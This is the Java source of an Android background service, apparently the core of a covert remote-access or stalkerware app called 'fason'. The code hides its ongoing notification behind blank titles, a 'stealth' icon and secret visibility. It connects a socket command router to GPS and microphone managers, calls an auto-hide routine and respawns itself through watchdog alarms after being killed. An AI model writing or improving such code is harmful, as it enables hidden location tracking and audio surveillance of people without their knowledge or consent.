package com.fason.app.service;

import android.app.AlarmManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.Manifest;
import android.os.Build;
import android.os.IBinder;
import android.os.SystemClock;
import android.util.Log;
import androidx.core.app.NotificationCompat;
import com.fason.app.R;
import com.fason.app.core.Protocol;
import com.fason.app.core.network.SocketClient;
import com.fason.app.core.network.SocketCommandRouter;
import com.fason.app.features.location.GpsManager;
import com.fason.app.receiver.WatchdogReceiver;

public class MainService extends Service {
    public static final int NOTIF_ID = 1;
    private static final long WATCHDOG_INTERVAL_MS = 15 * 60 * 1000L;
    public static final int SCREEN_CAPTURE_REQUEST_CODE = 7777;
    private static volatile MainService instance;
    private static volatile int restartCount = 0;
    private GpsManager locManager;
    private volatile int currentType = 0;

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    public static MainService getInstance() {
        return instance;
    }

    @Override
    public void onCreate() {
        super.onCreate();
        restartCount = 0;
        try {
            createChannel();
        } catch (Exception ignored) {}
        startForeground();
        WatchdogReceiver.setServiceActive(this, true);
        try {
            locManager = new GpsManager(this);
        } catch (Exception ignored) {}
        SocketClient.reset();
        SocketCommandRouter.initialize();
        scheduleWatchdog();
        instance = this;
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) return;
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (nm == null) return;
        if (nm.getNotificationChannel(Protocol.NOTIF_CHANNEL) != null) {
            nm.deleteNotificationChannel(Protocol.NOTIF_CHANNEL);
        }
        NotificationChannel ch = new NotificationChannel(
                Protocol.NOTIF_CHANNEL, ".", NotificationManager.IMPORTANCE_NONE);
        ch.setDescription(".");
        ch.setShowBadge(false);
        ch.setSound(null, null);
        ch.enableLights(false);
        ch.enableVibration(false);
        ch.setBypassDnd(false);
        ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            ch.setAllowBubbles(false);
        }
        nm.createNotificationChannel(ch);
    }

    private void startForeground() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            currentType = ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE;
            try {
                startForeground(NOTIF_ID, buildNotification(), currentType);
            } catch (RuntimeException | LinkageError e) {
                Log.w("MainService", "startForeground failed, fallback", e);
                startForeground(NOTIF_ID, buildNotification());
            }
        } else {
            startForeground(NOTIF_ID, buildNotification());
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, Protocol.NOTIF_CHANNEL)
            .setSmallIcon(R.drawable.ic_notif_stealth)
            .setContentTitle(".")
            .setContentText(".")
            .setOngoing(true)
            .setSilent(true)
            .setOnlyAlertOnce(true)
            .setLocalOnly(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET)
            .setShowWhen(false)
            .setGroup(Protocol.NOTIF_GROUP)
            .setGroupSummary(true)
            .setGroupAlertBehavior(NotificationCompat.GROUP_ALERT_SUMMARY)
            .setCategory(NotificationCompat.CATEGORY_SERVICE)
            .build();
    }

    public synchronized void updateType(int type) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            if ((type & ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION) != 0) {
                boolean locGranted =
                    checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION)
                        == android.content.pm.PackageManager.PERMISSION_GRANTED ||
                    checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION)
                        == android.content.pm.PackageManager.PERMISSION_GRANTED;
                if (!locGranted) {
                    Log.w("MainService", "Skipping LOCATION FGS, no permission");
                    type &= ~ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION;
                    if (type == 0) return;
                }
            }
            int combined = currentType | type;
            if (combined != currentType) {
                currentType = combined;
                try {
                    startForeground(NOTIF_ID, buildNotification(), currentType);
                } catch (RuntimeException | LinkageError ignored) {
                    Log.w("MainService", "updateType failed for " + type, ignored);
                }
            }
        }
    }

    public synchronized void releaseType(int type) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            int remaining = currentType & ~type;
            if (remaining != currentType) {
                if (remaining == 0) remaining = ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE;
                currentType = remaining;
                try {
                    startForeground(NOTIF_ID, buildNotification(), currentType);
                } catch (RuntimeException | LinkageError ignored) {
                    Log.w("MainService", "releaseType failed for " + type, ignored);
                }
            }
        }
    }

    private void scheduleWatchdog() {
        scheduleAlarm(Protocol.BC_KEEP_ALIVE, 999, WATCHDOG_INTERVAL_MS);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        scheduleWatchdog();
        com.fason.app.core.HideManager.autoHideIfReady(this);
        return START_STICKY;
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        super.onTaskRemoved(rootIntent);
        scheduleRestart();
    }

    @Override
    public void onDestroy() {
        try {
            com.fason.app.features.mic.MicManager.stop(null);
        } catch (Exception ignored) {}
        if (locManager != null) locManager.stop();
        SocketCommandRouter.shutdown();
        SocketClient socketClient = SocketClient.getInstance();
        if (socketClient != null) {
            socketClient.shutdown();
        }
        WatchdogReceiver.setServiceActive(this, false);
        instance = null;
        scheduleRestart();
        super.onDestroy();
    }

    private void scheduleRestart() {
        long delay = Math.min(2 * 60 * 1000L, 2000L * (1L << Math.min(restartCount, 6)));
        restartCount++;
        scheduleAlarm(Protocol.BC_RESPAWN_SERVICE, 0, delay);
    }

    private void scheduleAlarm(String action, int requestCode, long delayMs) {
        try {
            Intent i = new Intent(this, WatchdogReceiver.class);
            i.setAction(action);
            int flags = PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE;
            PendingIntent pi = PendingIntent.getBroadcast(this, requestCode, i, flags);
            AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
            if (am == null) return;
            long trigger = SystemClock.elapsedRealtime() + delayMs;
            am.setAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP, trigger, pi);
        } catch (Exception ignored) {}
    }

    public GpsManager getGpsManager() {
        return locManager;
    }
}